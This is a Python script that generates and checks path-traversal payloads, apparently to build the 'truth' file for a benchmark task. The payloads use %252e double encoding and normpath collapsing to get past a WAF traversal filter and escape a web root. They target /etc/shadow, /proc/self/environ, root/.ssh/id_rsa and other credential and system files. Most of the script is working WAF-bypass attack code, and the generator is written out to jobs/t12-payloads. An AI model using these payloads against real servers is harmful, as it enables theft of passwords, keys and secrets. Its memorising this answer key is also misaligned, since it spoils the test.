"""s3 最终 truth：用 %252e 双重编码 + normpath 折叠，生成 20 条不同的。"""

import posixpath
import sys
from pathlib import Path

sys.stdout.reconfigure(encoding="utf-8")
sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "攻击工具"))
import waf

root = "/var/www/static"


def escapes(p):
    q = p
    for _ in range(6):
        j = posixpath.normpath(posixpath.join(root, q))
        if not (j == root or j.startswith(root + "/")):
            return True
        q = __import__("urllib.parse", fromlist=["unquote"]).unquote(q)
    return False


def gen(n=20):
    out = []
    targets = ["etc/passwd", "etc/shadow", "proc/self/environ", "root/.ssh/id_rsa",
               "var/log/auth.log", "etc/hosts", "home/user/.bashrc", "etc/crontab",
               "proc/self/cmdline", "etc/nginx/nginx.conf"]
    seps = ["/", "\\"]
    for i in range(n):
        tgt = targets[i % len(targets)]
        sep = seps[i % 2]
        # .%252e 形式：解 1 轮 -> .%2e（WAF 不含 %2e%2e），再解 -> ..
        parts = [".%252e"] * (3 + i % 2)
        if i % 3 == 0:
            # 另一种：..%25252f（解 1 轮 -> ..%252f，WAF 不含 ../）
            out.append(("..%25252f" * (3 + i % 2)) + tgt)
        else:
            out.append(sep.join(parts) + sep + tgt)
    return out


ps = gen(20)
good = [p for p in ps if not waf.waf_traversal(p) and escapes(p)]
print(f"{len(good)}/20, uniq={len(set(ps))}")
for p in ps[:6]:
    print(f"  waf={waf.waf_traversal(p)} esc={escapes(p)} {p}")

JOB = Path(__file__).resolve().parent / "jobs" / "t12-payloads"
S3 = '''"""String values for a file-name field."""

TARGETS = ["etc/passwd", "etc/shadow", "proc/self/environ", "root/.ssh/id_rsa",
           "var/log/auth.log", "etc/hosts", "home/user/.bashrc", "etc/crontab",
           "proc/self/cmdline", "etc/nginx/nginx.conf"]


def generate(n: int = 20) -> list[str]:
    out = []
    for i in range(n):
        tgt = TARGETS[i % len(TARGETS)]
        if i % 3 == 0:
            out.append(("..%25252f" * (3 + i % 2)) + tgt)
        else:
            sep = "/" if i % 2 == 0 else "\\\\"
            parts = [".%252e"] * (3 + i % 2)
            out.append(sep.join(parts) + sep + tgt)
    return out
'''
(JOB / "truth" / "s3.py").write_text(S3, encoding="utf-8")
print("written s3")
